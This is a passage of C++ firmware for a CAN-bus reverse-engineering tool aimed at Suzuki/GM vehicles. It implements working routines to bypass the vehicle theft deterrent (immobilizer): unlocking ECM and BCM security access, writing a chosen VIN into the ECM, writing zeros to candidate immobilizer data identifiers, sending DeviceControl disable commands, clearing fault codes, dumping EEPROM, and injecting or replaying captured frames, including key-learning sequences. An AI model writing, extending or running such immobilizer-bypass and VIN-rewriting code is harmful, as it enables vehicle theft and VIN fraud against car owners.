        uint32_t remaining = (elapsed < VTD_TIMER_SECONDS) ? (VTD_TIMER_SECONDS - elapsed) : 0;
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_),
                 "BCM Timer %u:%02u / %u:%02u",
                 (unsigned)(elapsed / 60), (unsigned)(elapsed % 60),
                 (unsigned)(VTD_TIMER_SECONDS / 60), (unsigned)(VTD_TIMER_SECONDS % 60));

        // TesterPresent cada 2 segundos
        if (now - vtdReinsertLastTP_ >= 2000) {
            vtdReinsertLastTP_ = now;
            uint8_t tpReq[1] = { GMLAN_SID_TESTER_PRESENT };
            rLen = sizeof(resp);
            bool tpOk = gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, tpReq, 1, resp, rLen) &&
                        rLen >= 1 && resp[0] == (GMLAN_SID_TESTER_PRESENT + 0x40);
            if (elapsed % 30 == 0) {
                Serial.printf("[VTD-RI] Timer BCM: %u:%02u / %u:%02u  TP=%s\n",
                              (unsigned)(elapsed / 60), (unsigned)(elapsed % 60),
                              (unsigned)(VTD_TIMER_SECONDS / 60), (unsigned)(VTD_TIMER_SECONDS % 60),
                              tpOk ? "OK" : "FAIL");
            }
            feedWatchdog();
        }

        if (elapsed >= VTD_TIMER_SECONDS) {
            Serial.println("[VTD-RI] ★ TIMER BCM COMPLETO ★");
            vtdReinsertStep_ = VTDR_RETURN_BCM;
        }
        break;
    }

    case VTDR_RETURN_BCM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "BCM: ReturnToNormal");
        rLen = sizeof(resp);
        Serial.printf("[VTD-RI] ReturnToNormal BCM ... ");
        if (vtdGMLANSend(GMLAN_SID_RETURN_TO_NORMAL, nullptr, 0, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_RETURN_TO_NORMAL + 0x40)) {
            Serial.println("✓ OK");
        } else {
            Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
        }

        // ── FASE 2: ECM via CANHS ──
        if (vtdReinsertVinOk_ && hsUds_) {
            vtdReinsertStep_ = VTDR_PROBE_ECM;
        } else {
            Serial.println("[VTD-RI] ⚠ Sin VIN o sin UDS CANHS — saltando ECM pairing");
            vtdReinsertStep_ = VTDR_CLEAR_DTCS;
        }
        break;
    }

    // ─── FASE 2: ECM (CANHS UDS) ──────────────────────────────────

    case VTDR_PROBE_ECM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "ECM: Probando CANHS (0x7E0)...");
        Serial.printf("[VTD-RI] Probing ECM (CANHS 0x7E0→0x7E8) ... ");

        configureUDS(hsUds_, 0x7E0, 0x7E8, 3000);
        // TesterPresent UDS
        uint8_t tpReq[] = { 0x3E, 0x00 };
        uint8_t tpResp[16]; uint16_t tpRLen = sizeof(tpResp);
        if (hsUds_->rawSendReceive(tpReq, 2, tpResp, &tpRLen)) {
            Serial.println("✓ ECM responde");
            vtdReinsertStep_ = VTDR_INIT_DIAG_ECM;
        } else {
            Serial.println("✗ ECM no responde — saltando");
            vtdReinsertStep_ = VTDR_CLEAR_DTCS;
        }
        break;
    }

    case VTDR_INIT_DIAG_ECM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "ECM: Extended + Programming Session");
        Serial.printf("[VTD-RI] ECM Extended Session (0x10 0x03) ... ");

        // Extended Session
        uint8_t sessReq[] = { 0x10, 0x03 };
        uint8_t sessResp[16]; uint16_t srLen = sizeof(sessResp);
        bool extOk = hsUds_->rawSendReceive(sessReq, 2, sessResp, &srLen) && srLen >= 2 && sessResp[0] == 0x50;
        Serial.println(extOk ? "✓" : "✗");
        delay(100);

        // Programming Session
        Serial.printf("[VTD-RI] ECM Programming Session (0x10 0x02) ... ");
        uint8_t progReq[] = { 0x10, 0x02 };
        srLen = sizeof(sessResp);
        bool progOk = hsUds_->rawSendReceive(progReq, 2, sessResp, &srLen) && srLen >= 2 && sessResp[0] == 0x50;
        Serial.println(progOk ? "✓" : "✗");

        vtdReinsertStep_ = VTDR_SECURITY_ECM;
        vtdReinsertRetry_ = 0;
        break;
    }

    case VTDR_SECURITY_ECM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "ECM: Security Unlock");
        Serial.printf("[VTD-RI] ECM Security Unlock (adaptive) ... ");

        if (unlockSecurityAdaptive()) {
            Serial.println("✓ UNLOCKED");
            vtdReinsertStep_ = VTDR_WRITE_VIN_ECM;
        } else {
            // Try standard level 1
            if (unlockSecurity(true, 0x01)) {
                Serial.println("✓ UNLOCKED (Level 1)");
                vtdReinsertStep_ = VTDR_WRITE_VIN_ECM;
            } else {
                vtdReinsertRetry_++;
                if (vtdReinsertRetry_ >= 3) {
                    Serial.println("✗ Security ECM fallida — continuando");
                    vtdReinsertStep_ = VTDR_WRITE_VIN_ECM; // Try anyway
                } else {
                    delay(3000); feedWatchdog();
                }
            }
        }
        break;
    }

    case VTDR_WRITE_VIN_ECM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "ECM: Escribiendo VIN (0x2E → 0xF190)");
        Serial.printf("[VTD-RI] WriteDID ECM VIN (0x2E, DID 0xF190) = %s ... ", vtdReinsertVin_);

        // UDS WriteDataByIdentifier: SID=0x2E, DID=0xF190, data=VIN(17 bytes)
        uint8_t writeReq[20] = { 0x2E, 0xF1, 0x90 };
        uint8_t vinLen = strlen(vtdReinsertVin_);
        if (vinLen > 17) vinLen = 17;
        memcpy(&writeReq[3], vtdReinsertVin_, vinLen);
        // Pad with spaces if < 17
        for (uint8_t i = vinLen; i < 17; i++) writeReq[3 + i] = 0x20;

        uint8_t writeResp[16]; uint16_t wrLen = sizeof(writeResp);
        bool wrote = hsUds_->rawSendReceive(writeReq, 20, writeResp, &wrLen) &&
                     wrLen >= 3 && writeResp[0] == 0x6E;

        if (wrote) {
            Serial.println("✓ VIN ESCRITO EN ECM!");
        } else {
            uint8_t nrc = (wrLen >= 3 && writeResp[0] == 0x7F) ? writeResp[2] : 0xFF;
            Serial.printf("✗ NRC=0x%02X\n", nrc);

            // Intentar DID alternativo: 0x0090 (GMLAN style DID en UDS)
            Serial.printf("[VTD-RI] Retry WriteDID ECM (0x2E, DID 0x0090) ... ");
            uint8_t writeReq2[20] = { 0x2E, 0x00, 0x90 };
            memcpy(&writeReq2[3], vtdReinsertVin_, vinLen);
            for (uint8_t i = vinLen; i < 17; i++) writeReq2[3 + i] = 0x20;
            wrLen = sizeof(writeResp);
            wrote = hsUds_->rawSendReceive(writeReq2, 20, writeResp, &wrLen) &&
                    wrLen >= 3 && writeResp[0] == 0x6E;
            Serial.println(wrote ? "✓ VIN ESCRITO!" : "✗ FAILED");
        }

        vtdReinsertStep_ = VTDR_CLEAR_DTCS;
        break;
    }

    case VTDR_CLEAR_DTCS: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "Limpiando DTCs...");

        // Clear DTCs en BCM (GMLAN SID 0x04)
        Serial.printf("[VTD-RI] ClearDTC BCM ... ");
        rLen = sizeof(resp);
        bool bcmClr = vtdGMLANSend(GMLAN_SID_CLEAR_DTC, nullptr, 0, resp, rLen) &&
                      rLen >= 1 && resp[0] == (GMLAN_SID_CLEAR_DTC + 0x40);
        Serial.println(bcmClr ? "✓" : "✗");

        // Clear DTCs en ECM (UDS SID 0x14)
        if (hsUds_) {
            Serial.printf("[VTD-RI] ClearDTC ECM ... ");
            uint8_t clrReq[] = { 0x14, 0xFF, 0xFF, 0xFF };
            uint8_t clrResp[8]; uint16_t crLen = sizeof(clrResp);
            bool ecmClr = hsUds_->rawSendReceive(clrReq, 4, clrResp, &crLen) &&
                          crLen >= 1 && clrResp[0] == 0x54;
            Serial.println(ecmClr ? "✓" : "✗");

            // Return to default session on ECM
            uint8_t defReq[] = { 0x10, 0x01 };
            uint8_t defResp[8]; uint16_t drLen = sizeof(defResp);
            hsUds_->rawSendReceive(defReq, 2, defResp, &drLen);
        }

        vtdReinsertStep_ = VTDR_COMPLETE;
        break;
    }

    case VTDR_COMPLETE: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_),
                 "COMPLETO — Apagar IGN, esperar 2 min, arrancar");
        advancedOpState_ = OP_COMPLETE;
        Serial.println("╔═══════════════════════════════════════════════════════════╗");
        Serial.println("║  VTD REINSERT COMPLETO!                                  ║");
        Serial.println("║                                                          ║");
        Serial.println("║  Pasos siguientes:                                       ║");
        Serial.println("║  1. APAGAR ignición (OFF)                                ║");
        Serial.println("║  2. Esperar 2-3 minutos                                  ║");
        Serial.println("║  3. Girar IGN a RUN por 15 segundos                      ║");
        Serial.println("║  4. Intentar ARRANCAR el vehículo                        ║");
        Serial.println("║  5. Si no arranca, repetir pasos 1-4 hasta 3 veces       ║");
        Serial.println("║  6. Limpiar DTCs con scan tool                           ║");
        if (vtdReinsertVinOk_) {
            Serial.printf("║  VIN usado: %-17s                              ║\n", vtdReinsertVin_);
        }
        Serial.println("╚═══════════════════════════════════════════════════════════╝");
        break;
    }

    case VTDR_FAILED:
        advancedOpState_ = OP_ERROR;
        break;

    default: break;
    }

    feedWatchdog();
}

// ═══════════════════════════════════════════════════════════════════════
//  VTD DISABLE SCAN — Automated immobilizer disable attempt
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::startVTDDisableScan() {
    if (advancedOpState_ != OP_IDLE) {
        lastError_ = "Otra operación activa";
        return false;
    }
    vtdDisableStep_ = VTDD_PROBE_BCM;
    vtdDisableLastMs_ = 0;
    vtdDisableRetry_ = 0;
    vtdDisableDidIdx_ = 0;
    vtdDisableFoundCount_ = 0;
    vtdStateLen_ = 0;
    memset(vtdDisableStatus_, 0, sizeof(vtdDisableStatus_));
    strcpy(vtdDisableStatus_, "Iniciando...");
    advancedOpState_ = OP_VTD_DISABLE;
    Serial.println("[VTD-DIS] Starting VTD Disable Scan");
    return true;
}

void SuzukiReverseEngineering::stopVTDDisableScan() {
    vtdDisableStep_ = VTDD_IDLE;
    if (advancedOpState_ == OP_VTD_DISABLE) advancedOpState_ = OP_IDLE;
    Serial.println("[VTD-DIS] Stopped");
}

String SuzukiReverseEngineering::buildVTDDisableJSON() const {
    StaticJsonDocument<1024> doc;
    doc["type"] = "vtd_disable_status";
    doc["running"] = (vtdDisableStep_ > VTDD_IDLE && vtdDisableStep_ < VTDD_COMPLETE);
    const char* stepNames[] = {
        "IDLE","PROBE_BCM","INIT_DIAG","DISABLE_COMM","SEC_SEED","SEC_KEY",
        "READ_VTD_STATE","TRY_WRITE_DID","TRY_DEVCTRL","VERIFY",
        "RETURN_NORMAL","COMPLETE","FAILED"
    };
    uint8_t si = vtdDisableStep_ < 13 ? vtdDisableStep_ : 12;
    doc["step"] = stepNames[si];
    doc["stepNum"] = vtdDisableStep_;
    doc["status"] = vtdDisableStatus_;
    doc["foundDIDs"] = vtdDisableFoundCount_;

    // Include VTD state data if available
    if (vtdStateLen_ > 0) {
        char hex[192] = "";
        for (uint8_t i = 0; i < vtdStateLen_ && i < 64; i++) {
            char t[4]; sprintf(t, "%02X ", vtdStateData_[i]); strcat(hex, t);
        }
        doc["vtdData"] = hex;
    }
    // Include found DIDs
    if (vtdDisableFoundCount_ > 0) {
        JsonArray arr = doc.createNestedArray("dids");
        for (uint8_t i = 0; i < vtdDisableFoundCount_; i++) {
            char dh[8]; sprintf(dh, "0x%02X", vtdDisableFoundDIDs_[i]);
            arr.add(dh);
        }
    }

    String out;
    serializeJson(doc, out);
    return out;
}

void SuzukiReverseEngineering::updateVTDDisableScan() {
    if (vtdDisableStep_ == VTDD_IDLE || vtdDisableStep_ >= VTDD_COMPLETE) return;

    uint32_t now = millis();
    if (now - vtdDisableLastMs_ < 400) return;
    vtdDisableLastMs_ = now;

    uint8_t resp[64]; uint16_t rLen;
    bool ok;

    Serial.printf("[VTD-DIS] Step=%u retry=%u didIdx=%u\n",
                  vtdDisableStep_, vtdDisableRetry_, vtdDisableDidIdx_);

    switch (vtdDisableStep_) {
    case VTDD_PROBE_BCM: {
        strcpy(vtdDisableStatus_, "Probing BCM 0x241/0x641...");
        ok = gmlanTesterPresent(0x241, 0x641);
        if (ok) {
            Serial.println("[VTD-DIS] BCM responde en 0x241/0x641 ✓");
            vtdDisableRetry_ = 0;
            vtdDisableStep_ = VTDD_INIT_DIAG;
        } else {
            Serial.printf("[VTD-DIS] TesterPresent intento %u/4 falló\n", vtdDisableRetry_ + 1);
            if (++vtdDisableRetry_ > 3) {
                strcpy(vtdDisableStatus_, "BCM no responde");
                vtdDisableStep_ = VTDD_FAILED;
            }
        }
        break;
    }
    case VTDD_INIT_DIAG: {
        strcpy(vtdDisableStatus_, "InitDiagOp Programming...");
        // GMLAN SID 0x10 subfunc 0x02 = disableAllDTCs (Programming session)
        ok = gmlanInitiateDiagOp(0x02, 0x241, 0x641);
        if (ok) {
            Serial.println("[VTD-DIS] InitDiagOp 0x02 OK ✓");
            vtdDisableRetry_ = 0;
            vtdDisableStep_ = VTDD_DISABLE_COMM;
        } else {
            // Try extended session (subfunc 0x03)
            strcpy(vtdDisableStatus_, "InitDiag 0x02 failed, trying 0x03...");
            ok = gmlanInitiateDiagOp(0x03, 0x241, 0x641);
            if (ok) {
                Serial.println("[VTD-DIS] InitDiagOp 0x03 OK ✓");
                vtdDisableRetry_ = 0;
                vtdDisableStep_ = VTDD_DISABLE_COMM;
            } else {
                Serial.printf("[VTD-DIS] InitDiagOp intento %u/3 falló\n", vtdDisableRetry_ + 1);
                if (++vtdDisableRetry_ > 2) {
                    // Skip to DISABLE_COMM — some BCMs allow it without InitDiagOp
                    Serial.println("[VTD-DIS] InitDiagOp FAILED, continuando sin sesión...");
                    strcpy(vtdDisableStatus_, "InitDiag skip, trying DisableComm...");
                    vtdDisableRetry_ = 0;
                    vtdDisableStep_ = VTDD_DISABLE_COMM;
                }
            }
        }
        break;
    }
    case VTDD_DISABLE_COMM: {
        // GMLAN SID 0x28 — Silencia broadcasts del BCM (reduce tráfico bus)
        // Esto evita que el BCM inunde el bus con DPIDs (0x1001C040, etc.)
        // y permite que IsoTP::receive() capture respuestas diagnósticas sin ruido.
        strcpy(vtdDisableStatus_, "DisableNormalComm...");
        ok = gmlanDisableNormalComm(0x241, 0x641);
        if (ok) {
            Serial.println("[VTD-DIS] DisableNormalComm OK ✓ (bus silenciado)");
        } else {
            Serial.println("[VTD-DIS] DisableNormalComm rechazado (continúa con broadcasts)");
        }
        // Continuar independientemente del resultado — no es crítico
        vtdDisableRetry_ = 0;
        vtdDisableStep_ = VTDD_SECURITY_SEED;
        break;
    }
    case VTDD_SECURITY_SEED: {
        strcpy(vtdDisableStatus_, "Requesting Security Seed (SPS)...");
        ok = gmlanUnlockSPS(0x241, 0x641);
        if (ok) {
            Serial.println("[VTD-DIS] Security SPS unlocked! ✓");
            strcpy(vtdDisableStatus_, "Security SPS OK");
            vtdDisableStep_ = VTDD_READ_VTD_STATE;
            vtdDisableDidIdx_ = 0;
        } else {
            // Try DevCtrl security (subfunc 0x03/0x04)
            strcpy(vtdDisableStatus_, "SPS failed, trying DevCtrl...");
            ok = gmlanUnlockDevCtrl(0x241, 0x641);
            if (ok) {
                Serial.println("[VTD-DIS] Security DevCtrl unlocked! ✓");
                strcpy(vtdDisableStatus_, "Security DevCtrl OK");
                vtdDisableStep_ = VTDD_READ_VTD_STATE;
                vtdDisableDidIdx_ = 0;
            } else {
                // Skip security — still try to read DIDs (some may not require unlock)
                Serial.println("[VTD-DIS] Security FAILED, intentando DIDs sin unlock...");
                strcpy(vtdDisableStatus_, "No security, reading DIDs...");
                vtdDisableStep_ = VTDD_READ_VTD_STATE;
                vtdDisableDidIdx_ = 0;
            }
        }
        break;
    }
    // Skip SEC_KEY step - handled inline by gmlanUnlockSPS/gmlanUnlockDevCtrl
    case VTDD_SECURITY_KEY:
        vtdDisableStep_ = VTDD_READ_VTD_STATE;
        break;
    case VTDD_READ_VTD_STATE: {
        // Scan DIDs 0xA0-0xA8, 0xB0-0xB8 for VTD-related config
        static const uint8_t VTD_DIDS[] = {
            0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5, 0xA6, 0xA7, 0xA8,
            0xB0, 0xB1, 0xB2, 0xB3, 0xB5, 0xDE, 0xDF
        };
        static const uint8_t VTD_DID_COUNT = sizeof(VTD_DIDS);

        if (vtdDisableDidIdx_ < VTD_DID_COUNT) {
            // TesterPresent keep-alive every 4 DIDs to maintain diagnostic session
            if (vtdDisableDidIdx_ > 0 && (vtdDisableDidIdx_ % 4) == 0) {
                gmlanTesterPresent(0x241, 0x641);
            }
            uint8_t did = VTD_DIDS[vtdDisableDidIdx_++];
            uint8_t data[64]; uint8_t dLen = 0;
            snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                     "Reading DID 0x%02X (%u/%u)...", did, vtdDisableDidIdx_, VTD_DID_COUNT);
            ok = gmlanReadDID(did, data, dLen, 0x241, 0x641);
            if (ok && vtdDisableFoundCount_ < 16) {
                vtdDisableFoundDIDs_[vtdDisableFoundCount_++] = did;
                Serial.printf("[VTD-DIS] DID 0x%02X = ", did);
                for (uint8_t i = 0; i < dLen && i < 16; i++) Serial.printf("%02X ", data[i]);
                Serial.printf("(%u bytes)\n", dLen);
                // Save first VTD-relevant data found
                if (vtdStateLen_ == 0 && dLen > 0) {
                    memcpy(vtdStateData_, data, dLen);
                    vtdStateLen_ = dLen;
                }
            }
        } else {
            // Done scanning DIDs
            snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                     "DID scan done: %u DIDs found", vtdDisableFoundCount_);
            Serial.printf("[VTD-DIS] DID scan done: %u DIDs responded\n", vtdDisableFoundCount_);
            vtdDisableStep_ = VTDD_TRY_WRITE_DID;
            vtdDisableDidIdx_ = 0;
        }
        break;
    }
    case VTDD_TRY_WRITE_DID: {
        // Try to write VTD Fuel Disable = 0x00 to each found DID
        static const uint8_t WRITE_TARGETS[] = { 0xA1, 0xA2, 0xA3, 0xA4, 0xA5 };
        static const uint8_t WRITE_COUNT = sizeof(WRITE_TARGETS);

        if (vtdDisableDidIdx_ < WRITE_COUNT) {
            // Keep session alive before write attempts
            if (vtdDisableDidIdx_ == 0) gmlanTesterPresent(0x241, 0x641);
            uint8_t did = WRITE_TARGETS[vtdDisableDidIdx_++];
            uint8_t disableData[2] = {0x00, 0x00};
            snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                     "WriteDID 0x%02X = 0x00 (%u/%u)...", did, vtdDisableDidIdx_, WRITE_COUNT);
            ok = gmlanWriteDID(did, disableData, 1, 0x241, 0x641);
            if (ok) {
                Serial.printf("[VTD-DIS] ✅ WriteDID 0x%02X = 0x00 SUCCESS!\n", did);
                snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                         "WriteDID 0x%02X OK!", did);
                vtdDisableStep_ = VTDD_VERIFY;
                return;
            } else {
                Serial.printf("[VTD-DIS] WriteDID 0x%02X failed: %s\n", did, lastError_.c_str());
            }
        } else {
            // All WriteDID failed, try DeviceControl
            Serial.println("[VTD-DIS] All WriteDID failed, trying DeviceControl...");
            vtdDisableStep_ = VTDD_TRY_DEVCTRL;
            vtdDisableDidIdx_ = 0;
        }
        break;
    }
    case VTDD_TRY_DEVCTRL: {
        // Try DeviceControl with various CPIDs that might control VTD
        static const uint16_t CPIDS[] = {0x0100, 0x0101, 0x0102, 0x00FF, 0x0200};
        static const uint8_t CPID_COUNT = sizeof(CPIDS) / sizeof(CPIDS[0]);

        if (vtdDisableDidIdx_ < CPID_COUNT) {
            // Keep session alive before DevCtrl attempts
            if (vtdDisableDidIdx_ == 0) gmlanTesterPresent(0x241, 0x641);
            uint16_t cpid = CPIDS[vtdDisableDidIdx_++];
            uint8_t ctrl[1] = {0x00}; // Disable
            snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                     "DevCtrl CPID=0x%04X (%u/%u)...", cpid, vtdDisableDidIdx_, CPID_COUNT);
            ok = gmlanDeviceControl(cpid, ctrl, 1, 0x241, 0x641);
            if (ok) {
                Serial.printf("[VTD-DIS] ✅ DevCtrl CPID=0x%04X SUCCESS!\n", cpid);
                snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_),
                         "DevCtrl 0x%04X OK!", cpid);
                vtdDisableStep_ = VTDD_VERIFY;
                return;
            }
        } else {
            // All failed
            strcpy(vtdDisableStatus_, "No method succeeded - verify manually");
            vtdDisableStep_ = VTDD_VERIFY;
        }
        break;
    }
    case VTDD_VERIFY: {
        // Re-read VTD state to check if anything changed
        strcpy(vtdDisableStatus_, "Verifying VTD state...");
        uint8_t data[64]; uint8_t dLen = 0;
        // Re-read first found DID
        if (vtdDisableFoundCount_ > 0) {
            ok = gmlanReadDID(vtdDisableFoundDIDs_[0], data, dLen, 0x241, 0x641);
            if (ok) {
                char hex[128] = "";
                for (uint8_t i = 0; i < dLen && i < 32; i++) { char t[4]; sprintf(t, "%02X ", data[i]); strcat(hex, t); }
                snprintf(vtdDisableStatus_, sizeof(vtdDisableStatus_), "Verify DID 0x%02X: %s", vtdDisableFoundDIDs_[0], hex);
            }
        }
        vtdDisableStep_ = VTDD_RETURN_NORMAL;
        break;
    }
    case VTDD_RETURN_NORMAL: {
        strcpy(vtdDisableStatus_, "ReturnToNormal...");
        gmlanReturnToNormal(0x241, 0x641);
        vtdDisableStep_ = VTDD_COMPLETE;
        strcpy(vtdDisableStatus_, "Scan completo");
        if (advancedOpState_ == OP_VTD_DISABLE) advancedOpState_ = OP_IDLE;
        Serial.println("[VTD-DIS] Scan complete");
        break;
    }
    default:
        break;
    }
}

// ═══════════════════════════════════════════════════════════════════════
//  EEPROM DUMP
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startEEPROMDump(uint32_t start_addr, uint32_t length, bool use_canhs) {
    if (length > MAX_EEPROM_DUMP_SIZE) length = MAX_EEPROM_DUMP_SIZE;
    if (eepromBuffer_) free(eepromBuffer_);
    eepromBuffer_ = (uint8_t*)malloc(length);
    if (!eepromBuffer_) return;
    memset(eepromBuffer_, 0xFF, length);
    eepromAddr_ = start_addr;
    eepromEndAddr_ = start_addr + length;
    eepromBytesRead_ = 0;
    eepromUseCANHS_ = use_canhs;
    eepromDumpActive_ = true;
    advancedOpState_ = OP_EEPROM_DUMP;
    lastEepromMs_ = 0;
    Serial.printf("[REVENG] EEPROM dump 0x%06X len=%u\n", start_addr, length);
}

void SuzukiReverseEngineering::stopEEPROMDump() {
    eepromDumpActive_ = false;
    advancedOpState_ = OP_IDLE;
}

void SuzukiReverseEngineering::updateEEPROMDump() {
    if (!eepromDumpActive_ || !eepromBuffer_) return;
    uint32_t now = millis();
    if (now - lastEepromMs_ < 200) return;
    lastEepromMs_ = now;
    
    // Read 16 bytes at a time
    uint32_t currentAddr = eepromAddr_ + eepromBytesRead_;
    if (currentAddr >= eepromEndAddr_) {
        eepromDumpActive_ = false;
        advancedOpState_ = OP_COMPLETE;
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "EEPROM dump complete: %u bytes", eepromBytesRead_);
        return;
    }
    
    uint16_t readLen = 16;
    if (currentAddr + readLen > eepromEndAddr_) readLen = eepromEndAddr_ - currentAddr;
    
    if (readMemory(currentAddr, readLen, &eepromBuffer_[eepromBytesRead_], eepromUseCANHS_)) {
        eepromBytesRead_ += readLen;
    }
    
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
             "EEPROM: %u/%u bytes", eepromBytesRead_, (uint32_t)(eepromEndAddr_ - eepromAddr_));
    feedWatchdog();
}

// ═══════════════════════════════════════════════════════════════════════
//  FUZZING INTELIGENTE
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startIntelligentFuzzing(uint8_t service, bool use_canhs) {
    advancedOpState_ = OP_FUZZING;
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Fuzzing SID 0x%02X...", service);
    Serial.printf("[REVENG] Fuzzing SID 0x%02X\n", service);
}

void SuzukiReverseEngineering::stopFuzzing() {
    advancedOpState_ = OP_IDLE;
}

// ═══════════════════════════════════════════════════════════════════════
//  INYECCIÓN
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::injectFrameImmediate(uint32_t id, const uint8_t* data, uint8_t dlc, InjectionBus bus) {
    if (bus == INJ_BUS_CANHS && canHW_) {
        uint8_t d[8]; memcpy(d, data, dlc);
        canHW_->sendMessage(id, d, dlc);
        Serial.printf("[REVENG] TX CANHS 0x%03X [%u]\n", id, dlc);
    } else if (bus == INJ_BUS_SWCAN && swcan_) {
        uint8_t d[8]; memcpy(d, data, dlc);
        swcan_->sendMessage(id, d, dlc);
        Serial.printf("[REVENG] TX SWCAN 0x%03X [%u]\n", id, dlc);
    }
}

bool SuzukiReverseEngineering::replayLearnedSequence(uint8_t sequence_idx, bool modify) {
    if (sequence_idx >= learnedSeqCount_) return false;
    LearnedSequence& seq = learnedSequences_[sequence_idx];
    
    Serial.printf("[REVENG] Replaying: %s (%u steps)\n", seq.name, seq.step_count);
    
    for (uint8_t i = 0; i < seq.step_count; i++) {
        auto& step = seq.steps[i];
        InjectionBus bus = step.use_canhs ? INJ_BUS_CANHS : INJ_BUS_SWCAN;
        injectFrameImmediate(step.id, step.data, step.dlc, bus);
        if (step.delay_after_ms > 0) {
            delay(step.delay_after_ms);
            feedWatchdog();
        }
    }
    
    seq.replay_count++;
    return true;
}

bool SuzukiReverseEngineering::replayPattern(uint16_t pattern_id) {
    if (pattern_id >= patternCount_) return false;
    DetectedPattern& pat = detectedPatterns_[pattern_id];
    
    for (uint8_t i = 0; i < pat.frame_count; i++) {
        uint16_t idx = pat.frame_indices[i];
        if (idx >= captureCount_) continue;
        RevEngFrame& f = capturedFrames_[idx];
        InjectionBus bus = f.is_swcan ? INJ_BUS_SWCAN : INJ_BUS_CANHS;
        injectFrameImmediate(f.id, f.data, f.dlc, bus);
        if (i + 1 < pat.frame_count) {
            uint16_t nextIdx = pat.frame_indices[i + 1];
            if (nextIdx < captureCount_) {
                uint16_t delayMs = capturedFrames_[nextIdx].timestamp_ms - f.timestamp_ms;
                if (delayMs > 0 && delayMs < 5000) {
                    delay(delayMs);
                    feedWatchdog();
                }
            }
        }
    }
    return true;
}

void SuzukiReverseEngineering::injectTDM641Template() {
    uint8_t d[8] = {0x04, 0x27, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00};
    injectFrameImmediate(0x641, d, 8, INJ_BUS_SWCAN);
}

void SuzukiReverseEngineering::injectTDM621Template() {
    uint8_t d[8] = {0x04, 0x27, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00};
    injectFrameImmediate(0x621, d, 8, INJ_BUS_SWCAN);
}

void SuzukiReverseEngineering::injectKeyLearningSequence() {
    Serial.println("[REVENG] Injecting Key Learning Sequence...");
    injectTDM621Template();
    delay(100);
    injectTDM641Template();
    delay(100);
    feedWatchdog();
}

// ═══════════════════════════════════════════════════════════════════════
//  EXPORT FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════

const DetectedPattern* SuzukiReverseEngineering::getDetectedPatterns(uint8_t& count) const {
    count = patternCount_;
    return detectedPatterns_;
}

const RequestResponsePair* SuzukiReverseEngineering::getCorrelations(uint16_t& count) const {
    count = correlationCount_;
    return correlations_;
}

const IDStatistics* SuzukiReverseEngineering::getIDStatistics(uint8_t& count) const {
    count = idStatsCount_;
    return idStats_;
}

const LearnedSequence* SuzukiReverseEngineering::getLearnedSequences(uint8_t& count) const {
    count = learnedSeqCount_;
    return learnedSequences_;
}

String SuzukiReverseEngineering::getAnalysisStatus() const {
    char buf[256];
    snprintf(buf, sizeof(buf),
             "Frames:%u Pat:%u Corr:%u IDs:%u Seq:%u",
             captureCount_, patternCount_, correlationCount_, idStatsCount_, learnedSeqCount_);
    return String(buf);
}

String SuzukiReverseEngineering::exportPatternsJSON() {
    JsonDocument doc;
    JsonArray arr = doc.to<JsonArray>();
    for (uint8_t i = 0; i < patternCount_; i++) {
        DetectedPattern& p = detectedPatterns_[i];
        JsonObject obj = arr.add<JsonObject>();
        obj["id"] = p.pattern_id;
        obj["name"] = p.name;
        obj["category"] = categoryToString(p.primary_category);
        obj["confidence"] = p.confidence;
        obj["count"] = p.occurrence_count;
        obj["periodic"] = p.is_periodic;
        obj["interval"] = p.avg_interval_ms;
        obj["description"] = p.description;
    }
    String result;
    serializeJson(doc, result);
    return "{\"patterns\":" + result + "}";
}

String SuzukiReverseEngineering::exportLearnedSequencesJSON() {
    JsonDocument doc;
    JsonArray arr = doc.to<JsonArray>();
    for (uint8_t i = 0; i < learnedSeqCount_; i++) {
        LearnedSequence& s = learnedSequences_[i];
        JsonObject obj = arr.add<JsonObject>();
        obj["name"] = s.name;
        obj["description"] = s.description;
        obj["step_count"] = s.step_count;
        obj["requires_security"] = s.requires_security_unlock;
        obj["requires_session"] = s.requires_extended_session;
        obj["replays"] = s.replay_count;
    }
    String result;
    serializeJson(doc, result);
    return "{\"sequences\":" + result + "}";
}

String SuzukiReverseEngineering::exportStatisticsReport() {
    String r = "# REVENG v8.0 Analysis Report\\n";
    r += "## Capture Summary\\n";
    r += "- Frames: " + String(captureCount_) + "\\n";
    r += "- Patterns: " + String(patternCount_) + "\\n";
    r += "- Correlations: " + String(correlationCount_) + "\\n";
    r += "- Unique IDs: " + String(idStatsCount_) + "\\n";
    r += "- Sequences: " + String(learnedSeqCount_) + "\\n";
    r += "- Modules: " + String(discoveredModuleCount_) + "\\n";
    r += "\\n## Unique CAN IDs\\n";
    for (uint8_t i = 0; i < idStatsCount_; i++) {
        IDStatistics& s = idStats_[i];
        r += "- 0x" + String(s.can_id, HEX) + " (" + (s.is_swcan ? "SW" : "HS") + "): "
           + String(s.frame_count) + " frames";
